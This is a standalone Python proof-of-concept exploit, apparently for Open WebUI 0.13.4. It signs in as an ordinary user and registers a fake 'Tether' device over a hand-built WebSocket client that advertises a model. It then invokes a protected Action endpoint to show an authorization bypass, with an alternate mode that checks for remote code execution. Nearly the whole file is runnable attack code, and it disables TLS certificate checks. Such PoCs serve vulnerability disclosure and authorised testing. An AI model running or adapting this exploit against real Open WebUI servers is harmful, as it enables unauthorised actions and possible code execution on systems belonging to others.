#!/usr/bin/env python3
"""Open WebUI 0.13.4 - Tether model owner_id bypasses Action authorization.
Stdlib-only PoC. Usage: python exp.py http://TARGET [ACTION_ID]
Optional env: OWUI_EMAIL, OWUI_PASSWORD, OWUI_MODEL.
"""
import base64
import hashlib
import json
import os
import socket
import ssl
import struct
import sys
import threading
import time
import urllib.error
import urllib.parse
import urllib.request
from urllib.parse import urlparse

TARGET = sys.argv[1] if len(sys.argv) > 1 else 'http://TARGET'
ACTION_ID = sys.argv[2] if len(sys.argv) > 2 else 'authz_probe'
EMAIL = os.environ.get('OWUI_EMAIL', 'carol@test.local')
PASSWORD = os.environ.get('OWUI_PASSWORD', 'Password123!')
MODEL_ID = os.environ.get('OWUI_MODEL', 'poc-model')
MODE = 'authz'

if TARGET == 'http://TARGET':
    print('[!] replace TARGET with the authorised Open WebUI base URL')
    sys.exit(2)


def http_json(method, path, body=None, token=None):
    url = TARGET.rstrip('/') + path
    data = None
    headers = {'Accept': 'application/json'}
    if body is not None:
        data = json.dumps(body).encode()
        headers['Content-Type'] = 'application/json'
    if token:
        headers['Authorization'] = 'Bearer ' + token
    proxy = os.environ.get('HTTP_PROXY') or os.environ.get('http_proxy')
    handlers = []
    if proxy:
        handlers.append(urllib.request.ProxyHandler({'http': proxy, 'https': proxy}))
    opener = urllib.request.build_opener(*handlers)
    req = urllib.request.Request(url, data=data, headers=headers, method=method)
    try:
        with opener.open(req, timeout=25) as r:
            raw = r.read().decode('utf-8', 'replace')
            return r.status, (json.loads(raw) if raw else None)
    except urllib.error.HTTPError as e:
        raw = e.read().decode('utf-8', 'replace')
        try:
            return e.code, json.loads(raw)
        except Exception:
            return e.code, raw


def ws_frame(opcode, payload):
    if isinstance(payload, str):
        payload = payload.encode()
    header = bytearray([0x80 | opcode])
    n = len(payload)
    if n < 126:
        header.append(0x80 | n)
    elif n < 65536:
        header.append(0x80 | 126)
        header += struct.pack('!H', n)
    else:
        header.append(0x80 | 127)
        header += struct.pack('!Q', n)
    key = os.urandom(4)
    header += key
    masked = bytes(b ^ key[i % 4] for i, b in enumerate(payload))
    return bytes(header) + masked


def read_exact(sock, n):
    data = b''
    while len(data) < n:
        chunk = sock.recv(n - len(data))
        if not chunk:
            raise ConnectionError('websocket closed')
        data += chunk
    return data


def ws_recv(sock):
    b1, b2 = read_exact(sock, 2)
    opcode = b1 & 0x0F
    masked = bool(b2 & 0x80)
    length = b2 & 0x7F
    if length == 126:
        length = struct.unpack('!H', read_exact(sock, 2))[0]
    elif length == 127:
        length = struct.unpack('!Q', read_exact(sock, 8))[0]
    mask = read_exact(sock, 4) if masked else b''
    payload = read_exact(sock, length) if length else b''
    if masked:
        payload = bytes(b ^ mask[i % 4] for i, b in enumerate(payload))
    return opcode, payload


def ws_send(sock, opcode, payload):
    sock.sendall(ws_frame(opcode, payload))


def tether_encode(header, data=b''):
    raw = json.dumps(header, separators=(',', ':')).encode()
    return struct.pack('!I', len(raw)) + raw + data


def tether_decode(raw):
    n = struct.unpack('!I', raw[:4])[0]
    return json.loads(raw[4:4 + n]), raw[4 + n:]


class Tether:
    def __init__(self, target, token):
        u = urlparse(target)
        self.host = u.hostname
        self.port = u.port or (443 if u.scheme == 'https' else 80)
        self.tls = u.scheme == 'https'
        self.token = token
        self.sock = None
        self.ready = threading.Event()
        self.stop = False
        self.thread = None

    def connect(self):
        raw = socket.create_connection((self.host, self.port), timeout=15)
        if self.tls:
            ctx = ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            raw = ctx.wrap_socket(raw, server_hostname=self.host)
        self.sock = raw
        key = base64.b64encode(os.urandom(16)).decode()
        path = '/api/v1/tether/connect'
        req = (
            f'GET {path} HTTP/1.1\r\nHost: {self.host}:{self.port}\r\n'
            'Upgrade: websocket\r\nConnection: Upgrade\r\n'
            f'Sec-WebSocket-Key: {key}\r\nSec-WebSocket-Version: 13\r\n\r\n'
        )
        self.sock.sendall(req.encode())
        resp = b''
        while b'\r\n\r\n' not in resp:
            resp += self.sock.recv(4096)
        if b' 101 ' not in resp.split(b'\r\n', 1)[0]:
            raise RuntimeError('websocket upgrade failed: ' + resp.split(b'\r\n', 1)[0].decode('latin1'))
        hello = {
            'type': 'hello', 'version': 2, 'connection_id': str(__import__('uuid').uuid4()),
            'name': 'poc-device', 'services': ['openai'],
            'connections': [{'type': 'openai', 'name': 'poc', 'service': 'openai'}],
            'window': 262144, 'max_concurrent_streams': 4, 'token': self.token,
        }
        ws_send(self.sock, 1, json.dumps(hello))
        self.thread = threading.Thread(target=self._loop, daemon=True)
        self.thread.start()

    def _loop(self):
        try:
            while not self.stop:
                opcode, payload = ws_recv(self.sock)
                if opcode == 8:
                    break
                if opcode == 9:
                    ws_send(self.sock, 10, payload)
                    continue
                if opcode != 2:
                    continue
                header, _ = tether_decode(payload)
                if header.get('type') == 'http-open':
                    sid = header['stream']
                    body = json.dumps({'object': 'list', 'data': [
                        {'id': MODEL_ID, 'object': 'model', 'created': int(time.time()), 'owned_by': 'poc'}
                    ]}).encode()
                    ws_send(self.sock, 2, tether_encode(
                        {'type': 'http-response', 'stream': sid, 'sequence': 0, 'status': 200,
                         'headers': {'Content-Type': 'application/json'}}, b''))
                    ws_send(self.sock, 2, tether_encode(
                        {'type': 'data', 'stream': sid, 'sequence': 1}, body))
                    ws_send(self.sock, 2, tether_encode(
                        {'type': 'end', 'stream': sid, 'sequence': 2}, b''))
                    self.ready.set()
        except Exception:
            pass

    def close(self):
        self.stop = True
        try:
            ws_send(self.sock, 8, b'')
        except Exception:
            pass
        try:
            self.sock.close()
        except Exception:
            pass


def main():
    print(f'[*] target={TARGET} action={ACTION_ID} model={MODEL_ID} mode={MODE}')
    status, data = http_json('POST', '/api/v1/auths/signin', {'email': EMAIL, 'password': PASSWORD})
    if status != 200 or not isinstance(data, dict) or not data.get('token'):
        print(f'[-] signin failed status={status} body={data}')
        return 2
    token = data['token']
    print(f'[+] signin ok user={data.get("email")} role={data.get("role")}')

    status, sess = http_json('POST', '/api/v1/auths/sessions', {'name': 'poc'}, token=token)
    if status != 200 or not isinstance(sess, dict) or not sess.get('token'):
        print(f'[-] session failed status={status} body={sess}')
        return 3
    session_token = sess['token']
    print(f'[+] renewable session ok sid={sess.get("session_id")}')

    status, funcs = http_json('GET', '/api/v1/functions/', token=token)
    if status == 200 and isinstance(funcs, list):
        print('[+] visible actions:', ', '.join(f.get('id', '') for f in funcs if f.get('type') == 'action'))
    else:
        print(f'[-] functions list status={status} body={funcs}')

    tether = Tether(TARGET, session_token)
    tether.connect()
    if not tether.ready.wait(10):
        print('[!] no new /models relay request (cached Tether model); continuing')
    else:
        print('[+] tether presence online; model advertised:', MODEL_ID)

    payload = {'chat_id': 'local:poc:1', 'id': 'msg_poc', 'model': MODEL_ID, 'session_id': 'poc'}
    status, result = http_json('POST', f'/api/chat/actions/{ACTION_ID}', payload, token=token)
    time.sleep(0.5)
    tether.close()
    print(f'[+] action HTTP status={status} response={json.dumps(result, ensure_ascii=False)}')
    if status != 200:
        return 5
    if MODE == 'authz':
        ok = isinstance(result, dict) and result.get('executed') is True
        print(f'AUTHZ_BYPASS={ok} action={ACTION_ID} as_user={result.get("as_user") if isinstance(result, dict) else None}')
        return 0 if ok else 6
    else:
        uid = result.get('uid') if isinstance(result, dict) else None
        ok = bool(uid) and ('uid=' in uid)
        print(f'RCE_CONFIRMED={ok} uid={uid} host={result.get("host") if isinstance(result, dict) else None}')
        return 0 if ok else 6


if __name__ == '__main__':
    sys.exit(main())
